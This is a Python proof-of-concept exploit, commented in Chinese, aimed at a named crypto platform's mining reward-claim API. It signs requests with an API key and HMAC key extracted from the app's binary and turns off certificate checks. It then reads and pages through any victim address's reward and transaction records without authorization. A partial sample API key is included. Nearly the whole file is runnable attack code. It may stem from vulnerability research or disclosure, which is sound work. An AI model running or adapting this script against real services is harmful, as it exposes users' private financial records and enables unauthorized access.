#!/usr/bin/env python3
# BitTap /mining/app/v1/miner/reward-claim/page
# 无 Authorization 按 address 分页读取任意地址的挖矿奖励领取明细（reward / txId / txTime）
# 用法: python3 poc.py 0x<victim_address> [https://app.bittap.com] [pageSize]
#
# 前置：APIKEY / KEY 从目标 APK lib/arm64-v8a/libapp.so 现取（strings -n 8），不要跨版本硬编码
import sys, ssl, json, time, random, string, hmac, hashlib
import urllib.request, urllib.error

ADDR      = sys.argv[1]
HOST      = (sys.argv[2] if len(sys.argv) > 2 else "https://app.bittap.com").rstrip("/")
PAGE_SIZE = int(sys.argv[3]) if len(sys.argv) > 3 else 20

# strings -n 8 libapp.so | grep -E 'X-BT-APIKEY|hmac'
APIKEY = "<X-BT-APIKEY: 从 libapp.so 现取>"      # 本目标实测示例: bta6g7e4bxmsqh3o4
KEY    = b"<HMAC key: 从 libapp.so 现取>"        # 本目标实测示例: 16 字节 ASCII 串
UA     = "Mozilla/5.0 (Linux; Android 13) okhttp/4.9.0"

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
OP = urllib.request.build_opener(urllib.request.ProxyHandler({}),          # 直连，避免环境代理
                                 urllib.request.HTTPSHandler(context=ctx))

def nonce16():
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(16))

def get(path, query):
    """query 必须与 URL 上的查询串完全一致（含参数顺序），canonical 才成立"""
    ts  = str(int(time.time() * 1000))
    nc  = nonce16()
    canon = (query + "&" if query else "&") + "timestamp=%s&nonce=%s" % (ts, nc)
    sig = hmac.new(KEY, canon.encode(), hashlib.sha256).hexdigest()
    url = HOST + path + (("?" + query) if query else "")
    req = urllib.request.Request(url, headers={
        "X-BT-APIKEY": APIKEY, "X-BT-SIGN": sig, "X-BT-NONCE": nc,
        "X-BT-TS": ts, "Client-Type": "app",
        "Accept": "application/json", "User-Agent": UA,
    })
    try:
        with OP.open(req, timeout=30) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

P = "/mining/app/v1/miner/reward-claim/page"

# a) 无参：服务端自曝身份参数名（参数校验先于鉴权）
st, txt = get(P, "")
print("[a] no-address  -> %s %s" % (st, txt[:200]))

# b) 零值对照：同结构但为空，排除“公开全量数据”
st, txt = get(P, "address=0x0000000000000000000000000000000000000000")
print("[b] zero-addr   -> %s %s" % (st, txt[:200]))

# c) 真实地址：横向读取他人领取明细
st, txt = get(P, "address=" + ADDR)
print("[c] victim      -> %s len=%d" % (st, len(txt)))
d = {}
try:
    d = json.loads(txt).get("data") or {}
    print("    total=%s pages=%s size=%s" % (d.get("total"), d.get("pages"), d.get("size")))
    for rec in (d.get("records") or [])[:3]:
        print("    reward=%s txId=%s txTime=%s" % (rec.get("reward"), rec.get("txId"), rec.get("txTime")))
except Exception as e:
    print("    parse-fail:", e)

# d) 分页枚举：pageSize 可调（20 -> 15 页 / 10 -> 29 页），脚本翻页即可拉全量
st, txt = get(P, "address=%s&pageNumber=1&pageSize=%d" % (ADDR, PAGE_SIZE))
try:
    d = json.loads(txt).get("data") or {}
    print("[d] pageSize=%d -> %s pages=%s total=%s" % (PAGE_SIZE, st, d.get("pages"), d.get("total")))
except Exception:
    print("[d] pageSize=%d -> %s %s" % (PAGE_SIZE, st, txt[:200]))

# e) 强证据：records[].txId 与链上 minerCore ClaimReward 事件日志比对
#    （eth_getLogs，合约 0x8c518e0EA19f25F45C6677071b46a147961387C7，topic0=ClaimReward）